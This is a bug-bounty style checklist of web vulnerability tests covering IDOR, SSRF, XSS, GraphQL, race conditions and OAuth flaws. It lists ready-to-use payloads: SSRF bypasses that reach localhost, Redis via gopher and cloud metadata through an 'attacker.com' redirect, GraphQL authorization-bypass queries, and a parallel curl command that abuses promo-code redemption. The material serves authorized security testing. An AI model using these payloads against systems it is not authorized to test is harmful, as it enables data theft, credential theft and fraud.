# Vulnerability Checklists

## IDOR — #1 Most Paid Web2 Class

| Variant | What to Test |
|---------|-------------|
| V1: Direct | Change object ID in URL `/api/users/123` → `/api/users/456` |
| V2: Body param | Change ID in POST/PUT JSON body |
| V3: GraphQL node | `{ node(id: "base64(OtherType:123)") { ... } }` |
| V4: Batch/bulk | `/api/users?ids=1,2,3,4,5` |
| V5: Nested | Change parent ID: `/orgs/{org_id}/users/{user_id}` |
| V6: Method swap | GET returns 403? Try PUT/PATCH/DELETE |
| V7: Version rollback | v2 blocked? Try `/api/v1/` |
| V8: Header injection | `X-User-ID: victim_id` |

**Testing**: Create two accounts (A=attacker, B=victim). Login as A, note IDs. Login as B, replay A's requests with A's IDs using B's auth.

## SSRF — Server-Side Request Forgery

| Bypass | Payload |
|--------|---------|
| Decimal IP | `http://2130706433/` |
| Hex IP | `http://0x7f000001/` |
| Octal IP | `http://0177.0.0.1/` |
| Short IP | `http://127.1/` |
| IPv6 | `http://[::1]/` |
| Redirect chain | `http://attacker.com/302→169.254.169.254` |
| DNS rebinding | Domain resolving to 127.0.0.1 |
| Protocol smuggling | `gopher://127.0.0.1:6379/_INFO` |

**Impact**: DNS-only = Info · Internal service = Medium · Cloud metadata = High · Metadata + exfil = Critical

## XSS — Cross-Site Scripting

**Sinks**: `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout(string)`, `new Function`

**Chains**: XSS + HttpOnly check → session steal · XSS + CSRF token → bypass · XSS + service worker → persistent

## GraphQL

- Introspection: `{ __schema { types { name fields { name } } } }`
- Missing field auth: `{ node(id: "base64(UserType:123)") { email } }`
- Batching: 100 login attempts in one JSON array
- Alias brute: 100 aliases in single query

## Race Conditions

- Coupon/promo code reuse
- Gift card concurrent redemption
- Fund transfer double-spend
- OTP brute via race

```bash
seq 20 | xargs -P 20 -I {} curl -s -X POST https://TARGET/redeem \
  -H "Authorization: Bearer $TOKEN" -d 'code=PROMO10' &
wait
```

## OAuth / OIDC

- Missing `state` → CSRF
- `redirect_uri` accepts wildcards → ATO
- Missing PKCE → code theft
- Implicit flow → token in referrer
